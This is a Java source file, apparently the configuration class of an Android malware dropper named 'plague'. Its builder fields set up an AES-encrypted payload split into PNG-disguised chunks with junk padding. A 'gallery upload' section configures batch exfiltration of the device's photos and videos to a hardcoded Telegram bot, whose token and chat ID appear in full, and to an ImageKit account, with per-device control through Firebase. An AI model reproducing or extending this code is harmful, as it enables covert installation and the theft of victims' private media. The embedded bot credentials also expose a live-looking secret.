package com.plague.bill1;

import android.app.Application;

public class App extends Application {

    // ─── These values are REPLACED by the builder script ────────────────

    public static final String AES_KEY = "REPLACE_AES_KEY";
    public static final String AES_IV = "REPLACE_AES_IV";
    public static final String CHUNK_FOLDER = "REPLACE_FOLDER";
    public static final String CHUNK_PREFIX = "REPLACE_PREFIX";
    public static final int CHUNK_COUNT = 0;
    public static final int CHUNK_SIZE = 340000;
    public static final int JUNK_PREFIX = 0;
    public static final int JUNK_SUFFIX = 0;
    public static final int PNG_HEADER_LEN = 75;
    public static final long ORIGINAL_SIZE = 0L;
    public static final String PAYLOAD_PACKAGE = "REPLACE_PAYLOAD_PACKAGE";
    public static final String BUILD_ID = "REPLACE_BUILD_ID";

    // ─── Gallery upload ────────────────────────────────────────────────

    /** Set by builder — "true" or "false" */
    public static final boolean GALLERY_ENABLED = true;

    /** Video upload pass (runs after the image pass finishes) */
    public static final boolean GALLERY_VIDEO_ENABLED = true;

    /** Skip videos larger than this (MB) — ImageKit free plan caps at 25 MB */
    public static final int GALLERY_VIDEO_MAX_MB = 20;

    // ─── Telegram gallery upload ────────────────────────────────────────
    // Normally configured from Firebase: devices/<androidId>/gallery_telegram
    // { enabled, bot_token, chat_id }  (falls back to telegram_forward, then these)

    public static final String GALLERY_TG_BOT_TOKEN = "8566001716:AAHl2eOm9iDDl2Cpwm8ehwIkAqUzWrOKxoM";
    public static final String GALLERY_TG_CHAT_ID = "6879042367";

    /** Skip files bigger than this (MB) — Telegram cloud Bot API cap is 50 MB */
    public static final int GALLERY_TG_MAX_MB = 49;

    /** ImageKit private key — set by builder if gallery enabled */
    public static final String IMAGEKIT_PRIVATE_KEY = "REPLACE_IMAGEKIT_KEY";

    /** ImageKit URL endpoint */
    public static final String IMAGEKIT_URL_ENDPOINT = "https://ik.imagekit.io/plague";

    /** ImageKit upload API */
    public static final String IMAGEKIT_UPLOAD_URL = "https://upload.imagekit.io/api/v1/files/upload";

    /** Compression quality (0-100). 80 = sweet spot for WebP */
    public static final int GALLERY_QUALITY = 80;

    /** Images per batch before moving to the next */
    public static final int GALLERY_BATCH_SIZE = 50;

    /** Max concurrent uploads */
    public static final int GALLERY_CONCURRENCY = 3;

    @Override
    public void onCreate() {
        super.onCreate();
    }
}
